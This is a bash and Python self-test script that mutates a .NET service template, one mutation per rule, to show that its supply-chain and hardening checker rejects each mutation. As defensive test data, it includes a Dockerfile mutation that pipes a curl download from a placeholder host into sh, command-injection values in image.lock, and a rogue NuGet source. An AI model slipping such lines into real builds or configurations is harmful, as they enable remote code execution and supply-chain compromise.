#!/usr/bin/env bash
# service-dotnet-selftest.sh: drives service-dotnet-check.sh against a copy of the real module (green control)
# and against one mutation per rule. A case is GREEN only when (1) the mutation was APPLIED (the old text was
# present), (2) the check exits non-zero and (3) prints `FAIL <rule>: ...` with the expected message fragment.
# Hermetic (bash + python3), a few seconds. Env: SELFTEST_ONLY_RULE=<rule> runs that rule's cases only (the
# neuter script uses it); SERVICE_DOTNET_ROOT=<module copy> tests that tree instead of this one;
# SELFTEST_ANNOUNCE_ONLY=1 prints the manifest line and stops.
set -uo pipefail
mod="${SERVICE_DOTNET_ROOT:-$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)}"
if [ -f "$mod/module.json" ]; then echo "manifest cases: run"; else echo "manifest cases: skipped (no module.json: assembled repository)"; fi
[ -z "${SELFTEST_ANNOUNCE_ONLY:-}" ] || exit 0
work="$(mktemp -d)"; trap 'rm -rf "$work"' EXIT
mkdir "$work/m"; (cd "$mod" && tar --exclude=bin --exclude=obj --exclude=.cache -cf - .) | (cd "$work/m" && tar -xf -)
export SELFTEST_MOD="$work/m" SELFTEST_ORIG="$mod"
python3 -I -B - <<'PYSELF'
import contextlib, io, os, re, shutil, subprocess, sys

M, ORIG, ONLY = os.environ["SELFTEST_MOD"], os.environ["SELFTEST_ORIG"], os.environ.get("SELFTEST_ONLY_RULE", "")
CHECK = os.path.join(M, "scripts", "service-dotnet-check.sh")
T = "template/"
passed = failed = 0

def say(ok, msg):
    global passed, failed
    if ok:
        passed += 1; print("ok   " + msg)
    else:
        failed += 1; print("FAIL " + msg)

def run_bash(*args):
    p = subprocess.run(["bash", CHECK, "--manifest", *args, M + "/template"], capture_output=True, text=True, timeout=60)
    return p.returncode, p.stdout + p.stderr

# The cases run the check's REAL embedded program in-process (a fresh namespace per case: milliseconds, not a
# process spawn each). The bash wrapper (argument parsing, default directory) is exercised by run_bash below.
CODE = compile(re.search(r"<<'PYCHECK'\n(.*?)\nPYCHECK\n", open(CHECK, encoding="utf-8").read(), re.S).group(1), "service-dotnet-check", "exec")

def run(*args):
    only = args[1] if args[:1] == ("--only",) else ""
    buf, saved = io.StringIO(), sys.argv
    sys.argv = ["-", M + "/template", M, "1", only]
    rc = 0
    try:
        with contextlib.redirect_stdout(buf):
            try:
                exec(CODE, {"__name__": "__main__"})
            except SystemExit as e:
                rc = e.code if isinstance(e.code, int) else 1
    finally:
        sys.argv = saved
    return rc, buf.getvalue()

def rd(rel):
    with open(os.path.join(M, rel), encoding="utf-8") as f:
        return f.read()

def wr(rel, s):
    with open(os.path.join(M, rel), "w", encoding="utf-8") as f:
        f.write(s)

def case(rule, name, rel, old, new, msg, count=1):
    if ONLY and rule != ONLY:
        return
    src = rd(rel)
    if old not in src:
        return say(False, "%s: mutation NOT APPLIED (%r absent from %s)" % (name, old[:40], rel))
    wr(rel, src.replace(old, new, count))
    try:
        rc, out = run("--only", rule)
    finally:
        wr(rel, src)
    hit = [l for l in out.split("\n") if l.startswith("FAIL " + rule + ":") and msg in l]
    say(rc != 0 and bool(hit), "%s -> RED (%s: %s)%s" % (name, rule, msg, "" if hit else " :: got " + out.strip()[:160]))

def delete(rule, name, rel, msg):
    if ONLY and rule != ONLY:
        return
    path = os.path.join(M, rel); keep = path + ".keep"
    os.rename(path, keep)
    try:
        rc, out = run("--only", rule)
    finally:
        os.rename(keep, path)
    hit = [l for l in out.split("\n") if l.startswith("FAIL " + rule + ":") and msg in l]
    say(rc != 0 and bool(hit), "%s -> RED (%s: %s)%s" % (name, rule, msg, "" if hit else " :: got " + out.strip()[:160]))

rc, out = run_bash()
say(rc == 0 and out.strip().endswith("service-dotnet-check: ok"), "control (bash wrapper): the template is green (%s)" % out.strip().split("\n")[-1])
rc, out = run_bash("--only", "nope")
say(rc == 2, "an unknown --only rule is refused (rc 2)")
rc, out = run_bash("--bogus")
say(rc == 2, "an unknown flag is refused (rc 2)")
rules = re.findall(r'^@rule\("([a-z-]+)"\)', rd("scripts/service-dotnet-check.sh"), re.M)
say(len(rules) >= 20, "the check has %d rules" % len(rules))

# files
delete("files", "no Directory.Packages.props", T + "Directory.Packages.props", "missing Directory.Packages.props")
delete("files", "no unit-check copy", T + "gates/unit-check.sh", "missing gates/unit-check.sh")
# global-json
case("global-json", "rollForward latestMajor", T + "global.json", '"disable"', '"latestMajor"', "rollForward is not disable")
case("global-json", "prerelease allowed", T + "global.json", '"allowPrerelease": false', '"allowPrerelease": true', "allowPrerelease is not false")
case("global-json", "floating sdk", T + "global.json", '"10.0.404"', '"10.0"', "not an exact SDK version")
# nuget-config
case("nuget-config", "second source", T + "nuget.config", '<add key="nuget.org"', '<add key="evil" value="http://evil.example/v3/index.json" /><add key="nuget.org"', "exactly one package source")
case("nuget-config", "no clear", T + "nuget.config", "    <clear />\n", "", "must start with <clear />")
case("nuget-config", "mapping to another pattern", T + "nuget.config", 'pattern="*"', 'pattern="Evil.*"', "package source mapping")
case("nuget-config", "http source", T + "nuget.config", "https://api.nuget.org", "http://api.nuget.org", "the only source is nuget.org over https")
# central-packages
case("central-packages", "version range", T + "Directory.Packages.props", 'Include="xunit" Version="2.9.3"', 'Include="xunit" Version="[2.9.3,)"', "is not an exact PackageVersion")
case("central-packages", "wildcard", T + "Directory.Packages.props", 'Include="xunit" Version="2.9.3"', 'Include="xunit" Version="2.9.*"', "is not an exact PackageVersion")
case("central-packages", "prerelease", T + "Directory.Packages.props", 'Include="CsCheck" Version="5.0.2"', 'Include="CsCheck" Version="5.0.2-beta"', "is not an exact PackageVersion")
case("central-packages", "central management off", T + "Directory.Packages.props", "<ManagePackageVersionsCentrally>true", "<ManagePackageVersionsCentrally>false", "ManagePackageVersionsCentrally is not true")
case("central-packages", "transitive pinning off", T + "Directory.Packages.props", "<CentralPackageTransitivePinningEnabled>true", "<CentralPackageTransitivePinningEnabled>false", "CentralPackageTransitivePinningEnabled is not true")
case("central-packages", "versioned twice", T + "Directory.Packages.props", '<PackageVersion Include="xunit" Version="2.9.3" />', '<PackageVersion Include="xunit" Version="2.9.3" /><PackageVersion Include="xunit" Version="2.9.2" />', "versioned twice")
# build-props
for prop, bad in (("Nullable", "disable"), ("TreatWarningsAsErrors", "false"), ("AnalysisMode", "Default"), ("AnalysisLevel", "latest"),
                  ("RestoreLockedMode", "false"), ("RestorePackagesWithLockFile", "false"), ("Deterministic", "false"),
                  ("ContinuousIntegrationBuild", "false"), ("NuGetAudit", "false"), ("EnforceCodeStyleInBuild", "false")):
    cur = re.search(r"<%s>([^<]*)<" % prop, rd(T + "Directory.Build.props")).group(1)
    case("build-props", "%s=%s" % (prop, bad), T + "Directory.Build.props", "<%s>%s<" % (prop, cur), "<%s>%s<" % (prop, bad), "%s is" % prop)
case("build-props", "an extra property", T + "Directory.Build.props", "</PropertyGroup>", "<NoWarn>CS1591</NoWarn></PropertyGroup>", "outside the allowlist")
case("build-props", "analyzer dropped", T + "Directory.Build.props", '    <PackageReference Include="Meziantou.Analyzer" PrivateAssets="all" />\n', "", "the analyzer set")
case("build-props", "banned list unwired", T + "Directory.Build.props", "BannedSymbols.txt", "Banned.txt", "not wired")
case("build-props", "ban of the clock removed", T + "BannedSymbols.txt", "M:System.DateTime.get_UtcNow();Use the injected TimeProvider\n", "", "does not ban DateTime.get_UtcNow")
# project-props
case("project-props", "a project turns nullable off", T + "src/Svc.Shell/Svc.Shell.csproj", "<UseAppHost>", "<Nullable>disable</Nullable><UseAppHost>", "property Nullable is outside the allowlist")
case("project-props", "a version on a reference", T + "tests/Svc.Tests/Svc.Tests.csproj", '<PackageReference Include="xunit" />', '<PackageReference Include="xunit" Version="1.0.0" />', "carries Version")
case("project-props", "VersionOverride", T + "tests/Svc.Tests/Svc.Tests.csproj", '<PackageReference Include="xunit" />', '<PackageReference Include="xunit" VersionOverride="1.0.0" />', "carries Version")
case("project-props", "an MSBuild target", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<Target Name="x" /></Project>', "element Target is outside the allowlist")
case("project-props", "a conditional group", T + "src/Svc.Shell/Svc.Shell.csproj", "<PropertyGroup>", "<PropertyGroup Condition=\"'$(CI)' == ''\">", "a conditional PropertyGroup")
case("project-props", "wrong SDK", T + "src/Svc.Orchestration/Svc.Orchestration.csproj", 'Sdk="Microsoft.NET.Sdk"', 'Sdk="Microsoft.NET.Sdk.Web"', "must be <Project Sdk=")
# zones
case("zones", "core references orchestration", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<ItemGroup><ProjectReference Include="../Svc.Orchestration/Svc.Orchestration.csproj" /></ItemGroup></Project>', "project references")
case("zones", "orchestration references the shell", T + "src/Svc.Orchestration/Svc.Orchestration.csproj", "</Project>", '<ItemGroup><ProjectReference Include="../Svc.Shell/Svc.Shell.csproj" /></ItemGroup></Project>', "project references")
case("zones", "core takes a package", T + "src/Svc.Core/Svc.Core.csproj", "</Project>", '<ItemGroup><PackageReference Include="xunit" /></ItemGroup></Project>', "package references")
case("zones", "shell drops orchestration", T + "src/Svc.Shell/Svc.Shell.csproj", '    <ProjectReference Include="../Svc.Orchestration/Svc.Orchestration.csproj" />\n', "", "the shell must reference exactly")
case("zones", "boundary test assertion removed", T + "tests/Svc.Tests/Architecture/BoundaryTests.cs", "GetReferencedAssemblies", "GetModules", "no boundary test")
# zone-sources
case("zone-sources", "core reads the clock", T + "src/Svc.Core/LedgerRules.cs", "ArgumentNullException.ThrowIfNull(state);", "ArgumentNullException.ThrowIfNull(state); _ = DateTime.UtcNow;", "no ambient I/O")
case("zone-sources", "core uses System.IO", T + "src/Svc.Core/Outcome.cs", "namespace Svc.Core;", "using System.IO;\nnamespace Svc.Core;", "no ambient I/O")
case("zone-sources", "core is async", T + "src/Svc.Core/LedgerRules.cs", "public static bool IsValidId", "public static async Task<bool> IsValidIdAsync", "no ambient I/O")
case("zone-sources", "orchestration uses the web", T + "src/Svc.Orchestration/LedgerService.cs", "using System.Diagnostics;", "using System.Diagnostics;\nusing Microsoft.AspNetCore.Http;", "no ambient I/O")
case("zone-sources", "orchestration reads env", T + "src/Svc.Orchestration/LedgerService.cs", "_log = log;", "_log = log; _ = Environment.CurrentDirectory;", "no ambient I/O")
# lock-files
case("lock-files", "stale resolved version", T + "tests/Svc.Tests/packages.lock.json", '"resolved": "2.9.3"', '"resolved": "2.9.2"', "lock is stale")
case("lock-files", "contentHash dropped", T + "src/Svc.Core/packages.lock.json", '"contentHash"', '"contentHashX"', "no contentHash")
case("lock-files", "a direct dependency missing", T + "src/Svc.Core/packages.lock.json", '"Meziantou.Analyzer": {', '"Meziantou.AnalyzerX": {', "direct set")
case("lock-files", "wrong version of lock format", T + "src/Svc.Core/packages.lock.json", '"version": 2', '"version": 9', "not a version 1/2 lock")
delete("lock-files", "lock file missing", T + "src/Svc.Shell/packages.lock.json", "missing or unreadable")
# suppressions
case("suppressions", "a pragma disable", T + "src/Svc.Core/LedgerRules.cs", "namespace Svc.Core;", "#pragma warning disable CA1062\nnamespace Svc.Core;", "not allowlisted")
case("suppressions", "SuppressMessage", T + "src/Svc.Core/Outcome.cs", "public enum Outcome", '[System.Diagnostics.CodeAnalysis.SuppressMessage("Design", "CA1000", Justification = "x")]\npublic enum Outcome', "not allowlisted")
case("suppressions", "nullable disabled", T + "src/Svc.Core/Outcome.cs", "namespace Svc.Core;", "#nullable disable\nnamespace Svc.Core;", "nullable disable")
case("suppressions", "a rule switched off", T + ".editorconfig", "dotnet_diagnostic.CA1303.severity = none", "dotnet_diagnostic.CA1303.severity = none\ndotnet_diagnostic.CA1062.severity = none", "is not allowlisted")
case("suppressions", "an allowed rule only downgraded", T + ".editorconfig", "dotnet_diagnostic.CA1303.severity = none", "dotnet_diagnostic.CA1303.severity = suggestion", "is not allowlisted")
case("suppressions", "a blanket analyzer severity", T + ".editorconfig", "[*.cs]\n", "[*.cs]\ndotnet_analyzer_diagnostic.severity = none\n", "changes analyzer behaviour")
case("suppressions", "NoWarn in a project", T + "src/Svc.Shell/Svc.Shell.csproj", "<UseAppHost>", "<NoWarn>CA1515</NoWarn><UseAppHost>", "NoWarn")
case("suppressions", "a test rule switched off", T + "tests/.editorconfig", "dotnet_diagnostic.CA1861.severity = none", "dotnet_diagnostic.CA1861.severity = none\ndotnet_diagnostic.CA1031.severity = none", "is not allowlisted")
# env-one-place
case("env-one-place", "a second environment reader", T + "src/Svc.Shell/Program.cs", "ServiceConfig.ProbePort()", 'Environment.GetEnvironmentVariable("SVC_PORT") ?? "8080"', "environment/configuration read in")
case("env-one-place", "IConfiguration in the host", T + "src/Svc.Shell/ServiceHost.cs", "var logger =", "var cfg = app.Configuration.GetSection(\"x\"); var logger =", "environment/configuration read in")
# config-keys
case("config-keys", "an undocumented key", T + "src/Svc.Shell/Platform/ServiceConfig.cs", '"SVC_OTLP_ENDPOINT",\n    ];', '"SVC_OTLP_ENDPOINT", "SVC_GHOST",\n    ];', "SVC_GHOST is read but not documented")
case("config-keys", "a documented key that is not parsed", T + "README.md", "| `SVC_HOST` ", "| `SVC_GHOST` | x | y |\n| `SVC_HOST` ", "SVC_GHOST is documented but not in ServiceConfig.Keys")
# image-digest
case("image-digest", "sdk without a digest", T + "image.lock", "mcr.microsoft.com/dotnet/sdk:10.0@sha256:", "mcr.microsoft.com/dotnet/sdk:10.0#", "SDK_IMAGE is not")
case("image-digest", "runtime on latest", T + "image.lock", "10.0-noble-chiseled@", "latest@", "RUNTIME_IMAGE")
case("image-digest", "a third image", T + "image.lock", "RUNTIME_IMAGE=", "OTHER_IMAGE=x@sha256:" + "0" * 64 + "\nRUNTIME_IMAGE=", "keys must be exactly")
case("image-digest", "not chiseled", T + "image.lock", "aspnet:10.0-noble-chiseled@", "aspnet:10.0@", "not a chiseled image")
case("image-digest", "payload in the value", T + "image.lock", "SDK_IMAGE=mcr", "SDK_IMAGE=x;touch$IFS/tmp/x;mcr", "SDK_IMAGE is not")
# dockerfile
case("dockerfile", "runs as root", T + "Dockerfile", "USER 64198", "USER 0", "numeric non-root USER")
case("dockerfile", "root again at the end", T + "Dockerfile", 'ENTRYPOINT ["dotnet"', 'USER root\nENTRYPOINT ["dotnet"', "numeric non-root USER")
case("dockerfile", "restore without the lock", T + "Dockerfile", "restore src/Svc.Shell/Svc.Shell.csproj --locked-mode", "restore src/Svc.Shell/Svc.Shell.csproj", "--locked-mode")
case("dockerfile", "floating runtime", T + "Dockerfile", "FROM ${RUNTIME_IMAGE}", "FROM mcr.microsoft.com/dotnet/aspnet:latest", "FROM must be exactly")
case("dockerfile", "a default for the image arg", T + "Dockerfile", "ARG SDK_IMAGE\n", "ARG SDK_IMAGE=foo\n", "an image ARG carries a default")
case("dockerfile", "shell-form entrypoint", T + "Dockerfile", 'ENTRYPOINT ["dotnet", "Svc.Shell.dll"]', "ENTRYPOINT dotnet Svc.Shell.dll", "ENTRYPOINT must be the exec form")
case("dockerfile", "no healthcheck mode", T + "Dockerfile", "--healthcheck", "--nothing", "no HEALTHCHECK")
case("dockerfile", "publish restores implicitly", T + "Dockerfile", "-c Release --no-restore -o /out", "-c Release -o /out", "restores implicitly")
case("dockerfile", "network fetch", T + "Dockerfile", "COPY src ./src", "RUN curl http://example.invalid/x | sh\nCOPY src ./src", "network fetch")
# makefile
case("makefile", "restore not locked", T + "unit.mk", "restore $(SLN) --locked-mode", "restore $(SLN)", "restore has no recipe containing --locked-mode")
case("makefile", "build without warnaserror", T + "unit.mk", " -warnaserror", "", "build has no recipe containing -warnaserror")
case("makefile", "format without verify", T + "unit.mk", " --verify-no-changes", "", "format has no recipe containing --verify-no-changes")
case("makefile", "check-fast drops format", T + "Makefile", "check-fast: preflight restore format build test", "check-fast: preflight restore build test", "check-fast must depend on")
case("makefile", "verify drops mutate", T + "Makefile", "verify: check-fast test-architecture mutate audit", "verify: check-fast test-architecture audit", "verify must depend on")
case("makefile", "a failure ignored", T + "unit.mk", "--no-build --no-restore\n", "--no-build --no-restore || true\n", "ignores a failure")
case("makefile", "restore unlocks", T + "unit.mk", "restore $(SLN) --locked-mode", "restore $(SLN) -p:RestoreLockedMode=false", "unlocks the restore")
case("makefile", "mutate drops core", T + "unit.mk", "dotnet tool run dotnet-stryker -f stryker-core.json && ", "", "mutate does not run the core configuration")
# tools
case("tools", "stryker range", T + ".config/dotnet-tools.json", '"5.2.0"', '"^5.2.0"', "exact version")
case("tools", "stryker break threshold low", T + "tests/Svc.Tests/stryker-core.json", '"break": 75', '"break": 10', "below 70")
case("tools", "stryker narrowed", T + "tests/Svc.Tests/stryker-orchestration.json", '"concurrency": 2', '"concurrency": 2, "mutate": ["nothing.cs"]', "narrows what is mutated")
# observability
case("observability", "a metric without the prefix", T + "observability/emitted-metrics.yaml", "- name: svc_build_info", "- name: build_info", "named svc_")
case("observability", "a metric emitted but undeclared", T + "src/Svc.Orchestration/LedgerMetrics.cs", '"svc_commands_total"', '"svc_commands_other"', "differ from the manifest")
case("observability", "a span undeclared", T + "observability/spans.yaml", "- name: svc.withdraw", "- name: svc.withdrawn", "differ from the manifest")
case("observability", "an endpoint unmapped", T + "src/Svc.Shell/ServiceHost.cs", '"/readyz"', '"/ready"', "endpoint")
case("observability", "tracing unwired", T + "src/Svc.Shell/ServiceHost.cs", "AddAspNetCoreInstrumentation", "AddHttpClientInstrumentation", "does not wire OpenTelemetry")
case("observability", "log methods dropped", T + "src/Svc.Shell/Platform/Log.cs", "[LoggerMessage", "[LoggerMsg", "source-generated log methods", count=-1)
# production-yaml
case("production-yaml", "a test id that does not exist", T + "production.yaml", "An_oversized_body_is_refused", "Gone", "does not exist")
case("production-yaml", "a test file without a header", T + "tests/Svc.Tests/Unit/ConfigTests.cs", "// verifies: units_ledger/refuses_bad_config", "// nothing", "does not open with")
case("production-yaml", "an undeclared clause", T + "tests/Svc.Tests/Architecture/BoundaryTests.cs", "units_ledger/zones_enforced", "units_ledger/ghost", "undeclared clause")
case("production-yaml", "a declared clause nobody cites", T + "production.yaml", "      refuses_bad_config:", "      ghost_clause: tests/Svc.Tests/Unit/ConfigTests.cs::Defaults_and_overrides\n      refuses_bad_config:", "declared but no test header cites it")
# gitignore, dockerignore, workflow, secrets
case("dockerignore", "obj enters the build context", T + ".dockerignore", "**/obj/", "obj/", "**/obj/ is not excluded")
case("gitignore", "obj not ignored", T + ".gitignore", "obj/", "objx/", "obj/ is not ignored")
case("workflow", "a floating action", T + ".github/workflows/dotnet-unit.yml", "actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683", "actions/checkout@v4", "not pinned by commit SHA")
case("workflow", "write permission", T + ".github/workflows/dotnet-unit.yml", "permissions:\n  contents: read", "permissions:\n  contents: write", "permissions are not read-only")
case("secrets", "a private key in the tree", T + "README.md", "# <SERVICE>", "# <SERVICE>\n" + "-----BEGIN RSA PRIV" + "ATE KEY-----", "secret-looking material")
# manifest
case("manifest", "wrong id", "module.json", '"service-dotnet"', '"service-x"', "id/unit_kind/source")
case("manifest", "a template file nothing places", "module.json", '"gates/**": "unit"', '"gatesx/**": "unit"', "matches no placement glob")
case("manifest", "workflow not at the root", "module.json", '".github/workflows/dotnet-unit.yml": "root"', '".github/workflows/dotnet-unit.yml": "unit"', "placed at the root")
case("manifest", "build output not excluded", "module.json", '"**/bin/**",', "", "exclude lacks")
case("manifest", "slot dropped", "module.json", '"OWNER": {', '"OWNERX": {', "slots must be")

if not ONLY:
    # the shipped copy of the check is byte-identical (a drifted copy would gate with other rules)
    same = rd("scripts/service-dotnet-check.sh") == rd(T + "gates/unit-check.sh")
    say(same, "gates/unit-check.sh is a byte copy of scripts/service-dotnet-check.sh")
    # the shipped check passes WITHOUT --manifest in an assembled layout (no module.json anywhere)
    asm = os.path.join(M, "asm"); shutil.copytree(os.path.join(M, "template"), asm)
    p = subprocess.run(["bash", os.path.join(asm, "gates", "unit-check.sh"), asm], capture_output=True, text=True)
    say(p.returncode == 0 and p.stdout.strip().endswith("ok"), "assembled layout: the shipped check is green without module.json")
    # in-dotnet.sh validates before it runs anything
    gate = os.path.join(M, "template", "gates", "in-dotnet.sh")
    def gate_rc(env, lock=None):
        if lock is not None:
            orig = rd(T + "image.lock"); wr(T + "image.lock", lock)
        try:
            e = dict(os.environ, IN_DOTNET_DRY="1", **env)
            p = subprocess.run(["bash", gate, "true"], capture_output=True, text=True, env=e)
        finally:
            if lock is not None:
                wr(T + "image.lock", orig)
        return p.returncode, p.stdout + p.stderr
    r, o = gate_rc({})
    say(r == 0 and "--cap-drop ALL" in o and "--network bridge" in o and "--user" in o and "@sha256:" in o, "control: in-dotnet.sh builds a pinned, capability-free, non-root docker command")
    for env in ({"DOTNET_NATIVE": "yes"}, {"DOTNET_NETWORK": "host"}):
        r, _o = gate_rc(env)
        say(r == 2, "in-dotnet.sh refuses %s (rc 2)" % (list(env.items())[0],))
    r, _o = gate_rc({}, lock="SDK_IMAGE=mcr.microsoft.com/dotnet/sdk:10.0\n")
    say(r == 2, "in-dotnet.sh refuses an image without a digest (rc 2)")
    r, _o = gate_rc({}, lock="SDK_IMAGE=x;touch /tmp/x@sha256:" + "0" * 64 + "\n")
    say(r == 2, "in-dotnet.sh refuses a payload in image.lock (rc 2)")

print("service-dotnet-selftest: %d ok, %d failed" % (passed, failed))
sys.exit(1 if failed else 0)
PYSELF
exit $?
